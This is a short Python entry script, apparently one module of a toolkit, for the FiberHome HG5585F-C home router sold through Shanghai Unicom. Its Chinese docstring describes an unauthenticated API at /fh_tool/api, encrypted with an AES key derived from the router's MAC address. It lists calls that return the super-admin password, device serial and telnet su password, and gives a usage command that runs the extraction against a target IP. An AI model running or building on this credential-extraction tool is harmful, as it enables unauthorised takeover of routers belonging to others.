#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""烽火 HG5585F-C（上海联通，Pro 平台）

家族：烽火 Pro 平台（/fh_api + 未认证 /fh_tool/api）
默认端口：80（8080 未监听）
已确认（真机）：POST /fh_tool/api 用 MAC 派生 AES-128-CBC 密钥；
  GetAdminAccount → adminname / adminpwd（超管口令）
  GetDevInfo → 型号 / 版本 / SN；GetTelnetInfo → info4（su 密码）
用法：python3 models/hg5585f_c.py -H 192.168.1.1 -m AA:BB:CC:DD:EE:FF
"""
import sys, os
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from models._base import run

if __name__ == "__main__":
    sys.exit(run("fiberhome-pro", 80))
